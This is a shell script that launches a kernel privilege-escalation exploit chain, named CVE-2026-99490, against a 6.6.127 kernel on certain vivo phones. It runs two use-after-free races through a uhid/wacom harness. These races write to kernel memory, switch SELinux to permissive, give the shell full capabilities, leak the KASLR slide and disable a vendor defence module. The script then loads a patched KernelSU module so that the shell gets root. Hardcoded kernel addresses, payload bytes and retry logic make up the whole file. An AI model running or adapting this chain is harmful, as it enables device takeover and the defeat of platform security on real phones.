#!/system/bin/sh
# CVE-2026-99490 / 6.6.127 (g74f250df7ca1: vivo PD2408 / PD2520) launcher for the naiwa payload runner.
# Runs as Stellar's uid-2000 shell.  Two wacom UAF races:
#   race A: selinux_state + cred(cap_permitted) + __tracepoint_sys_exit.funcs
#           -> permissive, full effective caps, vr kill-hook off, leak slide/phle
#   race B: hooks_defend load_module pre_handler + cred + module_notify_list.head
#           -> finit_module(allow_shell=1) of the bound manager LKO
# One clean boot = one attempt.  A reclaim miss parks the harness process; never
# kill it, reboot the device instead.
set -u

DIR="${NAIWA_PAYLOAD_DIR:-$(cd "$(dirname "$0")" && pwd)}"
cd "$DIR" || exit 1

PKG="${NAIWA_ROOT_MANAGER_PACKAGE:-me.weishu.kernelsu}"
REL="$(uname -r)"
BASE="/data/local/tmp"
WORK="$BASE/naiwa-99490"
PROFILE="$DIR/p99490-$REL.txt"
HARNESS="$DIR/cve99490"
KOPATCH="$DIR/ko_patch"
SYMSGZ="$DIR/syms-$REL.bin"
BOOT_MARK="$BASE/naiwa-99490.boot"
POISON="$BASE/naiwa-99490.poison"
LOGA="$WORK/raceA.log"
LOGB="$WORK/raceB.log"
POSA="$WORK/raceA.pos"
POSB="$WORK/raceB.pos"

# link-time addresses (6.6.127 g74f250df7ca1; harness adds the KASLR slide)
SELINUX_LINK="0xffffffc08239a170"
VR_LINK="0xffffffc0822f37a8"
NHLE_LINK="0xffffffc0821ec4e8"
GATES="$DIR/gates-$REL.env"
if [ -f "$GATES" ]; then
    . "$GATES"
fi

say() { echo "[99490] $*"; }
fail() { echo "[99490][!] $*"; exit 1; }

stream_log() {
    [ -f "$1" ] || return 0
    sz="$(wc -c < "$1" 2>/dev/null | tr -d ' \r\n')"
    pos="$(cat "$2" 2>/dev/null | tr -d ' \r\n')"
    case "$sz" in ''|*[!0-9]*) return 0 ;; esac
    case "$pos" in ''|*[!0-9]*) pos=0 ;; esac
    if [ "$sz" -gt "$pos" ]; then
        tail -c +$((pos + 1)) "$1" 2>/dev/null | sed 's/^/[99490] /'
        echo "$sz" > "$2"
    fi
}

su_ok() {
    for S in /system/bin/su /system/xbin/su /data/adb/ksu/bin/su /debug_ramdisk/su; do
        [ -x "$S" ] || continue
        OUT="$(timeout 5 "$S" -c 'id; cat /proc/self/attr/current' 2>&1)"
        echo "$OUT"
        case "$OUT" in
            *uid=0*)
                case "$OUT" in *u:r:ksu:s0*) return 0 ;; esac
                ;;
        esac
    done
    return 1
}

find_su() {
    for S in /system/bin/su /system/xbin/su /data/adb/ksu/bin/su /debug_ramdisk/su; do
        [ -x "$S" ] && { echo "$S"; return 0; }
    done
    return 1
}

valid_kaddr() {
    case "$1" in
        0x????????????????) ;;
        *) return 1 ;;
    esac
    case "$1" in
        0xffff????????????) return 0 ;;
        *) return 1 ;;
    esac
}

# ---------------------------------------------------------------- precheck
say "release=$REL manager=$PKG"
[ -x "$HARNESS" ] || fail "missing harness $HARNESS"
[ -f "$PROFILE" ] || fail "missing profile $PROFILE"
[ -x "$KOPATCH" ] || fail "missing ko_patch $KOPATCH"
[ -f "$SYMSGZ" ] || fail "missing symbol table $SYMSGZ"
PROFILE_REL="$(sed -n 's/^release=//p' "$PROFILE" | head -n 1 | tr -d '\r')"
[ "$PROFILE_REL" = "$REL" ] || fail "profile release mismatch: profile=$PROFILE_REL device=$REL"
case "$REL" in 6.6.127*) ;; *) fail "this payload is only for 6.6.127" ;; esac

MODEL="$(getprop ro.product.model 2>/dev/null || true)"
DEVICE="$(getprop ro.product.device 2>/dev/null || true)"
PRODUCT="$(getprop ro.product.name 2>/dev/null || true)"
# Matching is by full kernel release in payload.json.  PD2520 shares the exact
# same boot kernel image as PD2408 (same sha256) and the vendor_boot
# hooks_defend.ko / vr.ko differ only in .modinfo and .note.gnu.build-id
# (same srcversion 2C862D49CD6FFDC18599CC0), so the 99490 offsets and gate
# layout are identical.  Do not gate on model name; validate the gate module
# srcversion below instead.
say "device model=${MODEL:-?} device=${DEVICE:-?} product=${PRODUCT:-?}"

# Fast path first: if the manager is already live and su works, this boot is
# already rooted.  A stale one-shot marker from an earlier failed attempt must
# not block the success path; clear it and finish without touching the kernel.
if grep -q '^kernelsu ' /proc/modules 2>/dev/null || [ -d /sys/module/kernelsu ]; then
    if su_ok; then
        say "kernelsu already live and su works"
        rm -f "$BOOT_MARK" "$POISON"
        echo "[+] fake chain complete"
        exit 0
    fi
    fail "kernelsu module already live but su is unusable; reboot required"
fi

BOOTID="$(cat /proc/sys/kernel/random/boot_id 2>/dev/null || true)"
if [ -n "$BOOTID" ] && [ -f "$BOOT_MARK" ] && [ "$(cat "$BOOT_MARK" 2>/dev/null || true)" = "$BOOTID" ]; then
    fail "this boot already ran the 99490 chain; reboot and run once (marker=$BOOT_MARK)"
fi
if [ -f "$BOOT_MARK" ]; then
    rm -f "$BOOT_MARK" "$POISON"
fi
rm -rf "$WORK"
mkdir -p "$WORK" || fail "cannot create $WORK"
chmod 777 "$WORK" 2>/dev/null || true

if [ -f "$POISON" ]; then
    rm -f "$POISON"
    say "cleared previous-boot poison marker"
fi

if grep -q '^kernelsu ' /proc/modules 2>/dev/null || [ -d /sys/module/kernelsu ]; then
    if su_ok; then
        say "kernelsu already live and su works"
        echo "[+] fake chain complete"
        exit 0
    fi
    fail "kernelsu module already live but su is unusable; reboot required"
fi

[ -e /dev/uhid ] || fail "/dev/uhid missing (this payload needs uhid access from shell)"
[ -r /dev/uhid ] && [ -w /dev/uhid ] || fail "/dev/uhid not readable/writable"
# Some g74f devices (e.g. PD2453) have no hooks_defend module.  The exploit
# still works with the reduced target set: race A = selinux + cred (+ vr if
# present), race B = cred only.  Only require the gate if it is loaded.
has_hd=0
has_vr=0
if [ -d /sys/module/hooks_defend ]; then
    has_hd=1
    HD_SRC="$(cat /sys/module/hooks_defend/srcversion 2>/dev/null | tr -d ' \r\n')"
    case "$HD_SRC" in
        ""|"2C862D49CD6FFDC18599CC0"|"2FC864A70E7AF604CF74112") ;;
        *) say "WARN hooks_defend srcversion=$HD_SRC differs from known layouts; attempting .bss+0x108" ;;
    esac
    say "hooks_defend srcversion=${HD_SRC:-unreadable} (known 2C862D49CD6FFDC18599CC0 / 2FC864A70E7AF604CF74112)"
fi
if [ -d /sys/module/vr ]; then has_vr=1; fi
say "runtime gates: has_hd=$has_hd has_vr=$has_vr"

# ---------------------------------------------------------------- manager ksud
find_manager_apk() {
    local p="$1" a=""
    a="$(pm path "$p" 2>/dev/null | sed -n 's/^package://p' | head -n 1)"
    if [ -z "$a" ]; then
        for F in /data/app/*/"$p"-*/base.apk /data/app/*/"$p"/base.apk; do
            [ -r "$F" ] && a="$F" && break
        done
    fi
    printf '%s' "$a"
}
APK="$(find_manager_apk "$PKG")"
if [ -z "$APK" ]; then
    for ALT in com.sukisu.nova me.weishu.kernelsu; do
        [ "$ALT" = "$PKG" ] && continue
        A="$(find_manager_apk "$ALT")"
        if [ -n "$A" ]; then
            say "manager package fallback: $PKG -> $ALT"
            PKG="$ALT"
            APK="$A"
            break
        fi
    done
fi
say "manager apk=${APK:-not-found}"

KSUD="$WORK/ksud"
KSUD_SRC=""
if [ -n "$APK" ]; then
    ADIR="$(dirname "$APK")"
    for LD in "$ADIR/lib/arm64" "$ADIR/lib/arm64-v8a"; do
        [ -d "$LD" ] || continue
        for F in "$LD"/*.so; do
            [ -f "$F" ] || continue
            SZ="$(wc -c < "$F" 2>/dev/null || echo 0)"
            [ "$SZ" -ge 2000000 ] || continue
            cp -f "$F" "$KSUD" 2>/dev/null || continue
            chmod 755 "$KSUD" 2>/dev/null || continue
            if timeout 5 "$KSUD" --version 2>/dev/null | grep -qiE 'uapi|ksud|kernelsu|sukisu'; then
                KSUD_SRC="$KSUD"
                break
            fi
            rm -f "$KSUD"
        done
        [ -n "$KSUD_SRC" ] && break
    done
fi
if [ -z "$KSUD_SRC" ]; then
    for F in /data/adb/ksu/bin/ksud /data/adb/ksud /system/bin/ksud /system/xbin/ksud \
        /data/local/tmp/ksud /data/local/tmp/naiwa-99490/ksud /data/local/tmp/naiwa-payloads/*/*/ksud; do
        if [ -f "$F" ] && [ -x "$F" ] && timeout 5 "$F" --version 2>/dev/null | grep -qiE 'uapi|ksud|kernelsu|sukisu'; then
            KSUD_SRC="$F"
            break
        fi
    done
fi
if [ -z "$KSUD_SRC" ] && [ -n "$APK" ] && command -v unzip >/dev/null 2>&1; then
    for Z in \
        lib/arm64-v8a/librtcnetjmwt.so \
        lib/arm64-v8a/libksud.so \
        lib/arm64-v8a/libksud_lib.so \
        lib/arm64-v8a/libksud64.so \
        lib/arm64-v8a/libksu.so \
        lib/arm64/libksud.so; do
        unzip -p "$APK" "$Z" > "$KSUD" 2>/dev/null
        if [ -s "$KSUD" ] && chmod 755 "$KSUD" 2>/dev/null &&
            timeout 5 "$KSUD" --version 2>/dev/null | grep -qiE 'uapi|ksud|kernelsu|sukisu'; then
            KSUD_SRC="$KSUD"
            break
        fi
        rm -f "$KSUD"
    done
fi
[ -n "$KSUD_SRC" ] || fail "manager ksud not found/executable (pkg=$PKG apk=${APK:-none}); install/launch KernelSU or SukiSU manager first (no kernel changes were made)"
[ "$KSUD_SRC" = "$KSUD" ] || cp -f "$KSUD_SRC" "$KSUD"
chmod 755 "$KSUD"
say "ksud=$KSUD_SRC"

MODNAME="$(grep -a -o 'android15-6\.6_kernelsu\.ko' "$KSUD" 2>/dev/null | head -n 1)"
if [ -z "$MODNAME" ]; then
    MODNAME="$(grep -a -o 'android15-6\.6[A-Za-z0-9_.-]*\.ko' "$KSUD" 2>/dev/null | head -n 1)"
fi
[ -n "$MODNAME" ] || MODNAME="android15-6.6_kernelsu.ko"
say "extracting $MODNAME"
"$KSUD" debug extract-binary "$MODNAME" "$WORK/manager.ko" > "$WORK/extract.log" 2>&1
EXTRACT_RC=$?
cat "$WORK/extract.log"
if [ "$EXTRACT_RC" -ne 0 ] || [ ! -s "$WORK/manager.ko" ]; then
    # Older KernelSU/SukiSU ksud builds have no `debug extract-binary`.
    # ko_extract scans the ksud ELF for the embedded 6.6.127 module.
    say "ksud debug extract-binary unavailable (rc=$EXTRACT_RC); trying ko_extract"
    if [ -x "$DIR/ko_extract" ]; then
        "$DIR/ko_extract" "$KSUD" "$WORK/manager.ko" "6.6.127" > "$WORK/ko_extract.log" 2>&1
        EXTRACT_RC=$?
        cat "$WORK/ko_extract.log"
    else
        say "ko_extract missing in payload dir"
    fi
fi
[ "$EXTRACT_RC" -eq 0 ] && [ -s "$WORK/manager.ko" ] || fail "manager LKO extraction failed (rc=$EXTRACT_RC)"

# ---------------------------------------------------------------- race A env
# selinux_state first 8 bytes: [enforcing=0, initialized=1, policycap0..5]
readcap() {
    v="$(cat "/sys/fs/selinux/policy_capabilities/$1" 2>/dev/null | tr -d ' \r\n')"
    if [ "$v" = "1" ]; then echo 01
    elif [ "$v" = "0" ]; then echo 00
    else echo xx; fi
}
C1="$(readcap network_peer_controls)"
C2="$(readcap open_perms)"
C3="$(readcap extended_socket_class)"
C4="$(readcap always_check_network)"
C5="$(readcap cgroup_seclabel)"
C6="$(readcap nnp_nosuid_transition)"
SEL8="0001${C1}${C2}${C3}${C4}${C5}${C6}"
case "$SEL8" in *x*) SEL8="0000000000000000" ;; esac
CAPS8="ffffffffff010000"
Z8="0000000000000000"
if [ "$has_vr" -eq 1 ] || [ "$has_hd" -eq 1 ]; then
    WA_TARGETS="s$SELINUX_LINK,cred+0x0,s$VR_LINK"
    WA_SPECS="0:32:2,64:32:2,128:32:2"
    WA_DATA="${SEL8}${CAPS8}${Z8}"
else
    WA_TARGETS="s$SELINUX_LINK,cred+0x0"
    WA_SPECS="0:32:2,64:32:2"
    WA_DATA="${SEL8}${CAPS8}"
fi
say "selinux8=$SEL8"

cat > "$WORK/raceA.sh" <<EOF
#!/system/bin/sh
export CVE99490_PROFILE='$PROFILE'
export WACOM_99490_RACE=1 WORKTOUCH_RACE=1 WTRACE_UDP=1
export P3_CREDLEAK=1 P3_WOFF=0x38 P3_WRSIZE=0 P3_WMULTI=1
export P3_WTARGETS='$WA_TARGETS'
export P3_WSPECS='$WA_SPECS'
export P3_WDATA='$WA_DATA'
export P3_SETUID=1 P3_SKIP_SETUID=1
export P3_GATE_LEAK=1 P3_GATE_INFO=1
export P3_PHASE4_MS=400 P3_PHASE4_SIG=1 P3_PHASE4_QUIET_MS=30
export P3_POSTREPORT_MS=60 P3_POSTREPORT_POLL=1 P3_REPORT_RETRY=2 P3_REPORT_RETRY_MS=60
export P3_TEAR_POLL=1 P3_MISS_HOLD_MS=150 P3_CLEANDELAY_MS=200 P3_CRED_TRIES=3
exec '$HARNESS' worktouch_race 4000
EOF
chmod 755 "$WORK/raceA.sh"

# Mark the boot before the one-shot trigger; failures from here need a reboot.
if [ -n "$BOOTID" ]; then
    echo "$BOOTID" > "$BOOT_MARK"
fi

RACEA_LIMIT="${CVE99490_RACEA_TIMEOUT:-150}"
RACEA_TRY=1
RACEA_MAX="${CVE99490_X_TRY:-4}"
while :; do
    say "starting race A (attempt $RACEA_TRY/$RACEA_MAX)"
    : > "$LOGA"
    : > "$POSA"
    if command -v setsid >/dev/null 2>&1; then
        setsid sh "$WORK/raceA.sh" </dev/null >"$LOGA" 2>&1 &
    else
        sh "$WORK/raceA.sh" </dev/null >"$LOGA" 2>&1 &
    fi
    echo "$!" > "$WORK/raceA.pid"

    RACEA_WAITED=0
    RACEA_TICKS=$((RACEA_LIMIT * 4))
    while [ "$RACEA_WAITED" -lt "$RACEA_TICKS" ]; do
        stream_log "$LOGA" "$POSA"
        if grep -q 'WTRACE=reclaim_miss_hold' "$LOGA" 2>/dev/null; then
            echo "$BOOTID" > "$POISON"
            stream_log "$LOGA" "$POSA"
            fail "race A reclaim miss: this boot is poisoned. Reboot required; do not kill the parked process."
        fi
        if grep -q 'WTRACE done' "$LOGA" 2>/dev/null; then
            break
        fi
        if grep -qE 'WTRACE multi target rejected|^refusing:|slide: no|cred leak failed|address verification failed|leak incomplete|profile release mismatch|CVE99490_PROFILE is required|WTRACE=reclaim_miss_hold' "$LOGA" 2>/dev/null; then
            break
        fi
        sleep 0.25
        RACEA_WAITED=$((RACEA_WAITED + 1))
    done
    stream_log "$LOGA" "$POSA"

    if grep -q 'WTRACE reclaim=true' "$LOGA" 2>/dev/null; then
        break
    fi
    if grep -q "X' address verification failed" "$LOGA" 2>/dev/null; then
        if [ "$RACEA_TRY" -lt "$RACEA_MAX" ]; then
            say "race A X' address verification failed before any kernel write; retrying (attempt $((RACEA_TRY + 1))/$RACEA_MAX)"
            RACEA_TRY=$((RACEA_TRY + 1))
            sleep 0.25
            continue
        fi
    fi
    if grep -q 'WTRACE=reclaim_miss_hold' "$LOGA" 2>/dev/null; then
        echo "$BOOTID" > "$POISON"
        fail "race A reclaim miss: reboot required; do not kill the parked process"
    fi
    if [ "$RACEA_WAITED" -ge "$RACEA_TICKS" ]; then
        fail "race A did not finish within ${RACEA_LIMIT}s; NOT killing (it may be parked). Reboot the device."
    fi
    fail "race A failed; see $LOGA"
done

sleep 0.2

SLIDE="$(sed -n 's/^WTRACE pad=.*slide=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' "$LOGA" | head -n 1)"
PHLE=""
NHLE=""
VR=""
if [ "$has_hd" -eq 1 ]; then
    PHLE="$(sed -n 's/.*phle=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' "$LOGA" | tail -n 1)"
    NHLE="$(sed -n 's/.*nhle=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' "$LOGA" | tail -n 1)"
    VR="$(sed -n 's/.*vr=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' "$LOGA" | tail -n 1)"
fi
say "leak: slide=${SLIDE:-?} phle=${PHLE:-n/a} nhle=${NHLE:-n/a} vr=${VR:-n/a} (has_hd=$has_hd has_vr=$has_vr)"
[ -n "$SLIDE" ] || fail "race A succeeded but slide was not found in $LOGA"
echo "$SLIDE" | grep -qE '^0x[0-9a-f]+$' || fail "bad slide '$SLIDE'"
if [ "$has_hd" -eq 1 ]; then
    valid_kaddr "$PHLE" || fail "race A did not leak phle (GATEINFO/GATELEAK); see $LOGA"
    valid_kaddr "$NHLE" || fail "bad nhle '$NHLE'"
    valid_kaddr "$VR" || fail "bad vr '$VR'"
else
    say "hooks_defend absent: skip gate leak (race B will only clear cred)"
fi
if grep -q 'WTRACE SETUID cap_perm_read=0x0' "$LOGA" 2>/dev/null; then
    fail "race A cred write did not land (CapPrm=0); boot is spent — reboot required"
fi
if grep -q 'WTRACE SETUID capset_rc=0' "$LOGA" 2>/dev/null; then
    say "race A capabilities raised"
else
    say "warning: race A capset rc not 0 or missing; gate reads may fail"
fi
say "gate info ok"

# ---------------------------------------------------------------- bind KO
gzip -dc "$SYMSGZ" > "$WORK/syms.txt" || fail "symbol table decompress failed"
"$KOPATCH" "$WORK/manager.ko" "$WORK/ko_bound.ko" "$WORK/syms.txt" "$SLIDE" "$REL" > "$WORK/ko_patch.log" 2>&1
PATCH_RC=$?
cat "$WORK/ko_patch.log"
[ "$PATCH_RC" -eq 0 ] && [ -s "$WORK/ko_bound.ko" ] && grep -q 'MISSING=0' "$WORK/ko_patch.log" \
    || fail "KO bind failed (rc=$PATCH_RC) — boot is spent; reboot required"

# ---------------------------------------------------------------- race B env
if [ "$has_hd" -eq 1 ]; then
    WB_TARGETS="$PHLE,cred+0x0,$NHLE"
    WB_SPECS="0:32:2,64:32:2,128:32:2"
    WB_DATA="${Z8}${CAPS8}${Z8}"
else
    WB_TARGETS="cred+0x0"
    WB_SPECS="0:32:2"
    WB_DATA="${CAPS8}"
fi
cat > "$WORK/raceB.sh" <<EOF
#!/system/bin/sh
export CVE99490_PROFILE='$PROFILE'
export WACOM_99490_RACE=1 WORKTOUCH_RACE=1 WTRACE_UDP=1
export P3_CREDLEAK=1 P3_WOFF=0x38 P3_WRSIZE=0 P3_WMULTI=1
export P3_WTARGETS='$WB_TARGETS'
export P3_WSPECS='$WB_SPECS'
export P3_WDATA='$WB_DATA'
export P3_SETUID=1 P3_SKIP_SETUID=1
export P3_PHASE4_MS=400 P3_PHASE4_SIG=1 P3_PHASE4_QUIET_MS=30
export P3_POSTREPORT_MS=60 P3_POSTREPORT_POLL=1 P3_REPORT_RETRY=2 P3_REPORT_RETRY_MS=60
export P3_TEAR_POLL=1 P3_MISS_HOLD_MS=150 P3_CLEANDELAY_MS=200 P3_CRED_TRIES=3
export P3_FILE='$WORK/ksud:/data/adb/ksud,$WORK/ksud:/data/adb/ksu/bin/ksud'
export P3_FINIT='$WORK/ko_bound.ko' P3_FINIT_ARGS='allow_shell=1'
exec '$HARNESS' worktouch_race 4000
EOF
chmod 755 "$WORK/raceB.sh"

RACEB_LIMIT="${CVE99490_RACEB_TIMEOUT:-180}"
RACEB_TRY=1
RACEB_MAX="${CVE99490_X_TRY:-4}"
while :; do
    say "starting race B (attempt $RACEB_TRY/$RACEB_MAX)"
    : > "$LOGB"
    : > "$POSB"
    if command -v setsid >/dev/null 2>&1; then
        setsid sh "$WORK/raceB.sh" </dev/null >"$LOGB" 2>&1 &
    else
        sh "$WORK/raceB.sh" </dev/null >"$LOGB" 2>&1 &
    fi
    echo "$!" > "$WORK/raceB.pid"

    RACEB_WAITED=0
    RACEB_TICKS=$((RACEB_LIMIT * 4))
    while [ "$RACEB_WAITED" -lt "$RACEB_TICKS" ]; do
        stream_log "$LOGB" "$POSB"
        if grep -q 'WTRACE=reclaim_miss_hold' "$LOGB" 2>/dev/null; then
            echo "$BOOTID" > "$POISON"
            stream_log "$LOGB" "$POSB"
            fail "race B reclaim miss: this boot is poisoned. Reboot required; do not kill the parked process."
        fi
        if grep -q 'WTRACE done' "$LOGB" 2>/dev/null; then
            break
        fi
        if grep -qE 'WTRACE multi target rejected|^refusing:|slide: no|cred leak failed|address verification failed|leak incomplete|profile release mismatch|CVE99490_PROFILE is required|WTRACE=reclaim_miss_hold' "$LOGB" 2>/dev/null; then
            break
        fi
        sleep 0.25
        RACEB_WAITED=$((RACEB_WAITED + 1))
    done
    stream_log "$LOGB" "$POSB"

    if grep -q 'WTRACE reclaim=true' "$LOGB" 2>/dev/null; then
        break
    fi
    if grep -q "X' address verification failed" "$LOGB" 2>/dev/null; then
        if [ "$RACEB_TRY" -lt "$RACEB_MAX" ]; then
            say "race B X' address verification failed before any kernel write; retrying (attempt $((RACEB_TRY + 1))/$RACEB_MAX)"
            RACEB_TRY=$((RACEB_TRY + 1))
            sleep 0.25
            continue
        fi
    fi
    if grep -q 'WTRACE=reclaim_miss_hold' "$LOGB" 2>/dev/null; then
        echo "$BOOTID" > "$POISON"
        fail "race B reclaim miss: reboot required; do not kill the parked process"
    fi
    if [ "$RACEB_WAITED" -ge "$RACEB_TICKS" ]; then
        fail "race B did not finish within ${RACEB_LIMIT}s; NOT killing (it may be parked). Reboot the device."
    fi
    fail "race B failed; see $LOGB"
done

if ! grep -q 'WTRACE FINIT .* rc=0' "$LOGB" 2>/dev/null; then
    echo "$BOOTID" > "$POISON"
    fail "finit_module failed or was blocked (rc!=0); boot is spent — reboot required"
fi
if ! grep -q 'WTRACE FINIT kernelsu_live=true' "$LOGB" 2>/dev/null; then
    echo "$BOOTID" > "$POISON"
    fail "finit_module returned 0 but kernelsu module is not live; reboot required"
fi
say "kernelsu module live"

# ---------------------------------------------------------------- criteria
SU_OK=0
for i in 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16; do
    if su_ok; then SU_OK=1; break; fi
    sleep 0.25
done
if [ "$SU_OK" -ne 1 ]; then
    echo "$BOOTID" > "$POISON"
    fail "kernelsu module live but su not usable yet; reboot required (log=$LOGB)"
fi

S="$(find_su)"
if [ -n "$S" ]; then
    OUT="$(timeout 20 "$S" -c 'id; cat /proc/self/attr/current; setenforce 1; getenforce' 2>&1)"
    echo "$OUT"
    case "$OUT" in *Enforcing*) ;; *) say "warning: setenforce 1 did not report Enforcing" ;; esac
fi
say "kernelsu module live=1"
echo "[ksu] handoff OK package=$PKG module=kernelsu"
echo "[+] fake chain complete"

rm -f "$BOOT_MARK"
rm -rf "$WORK"
exit 0
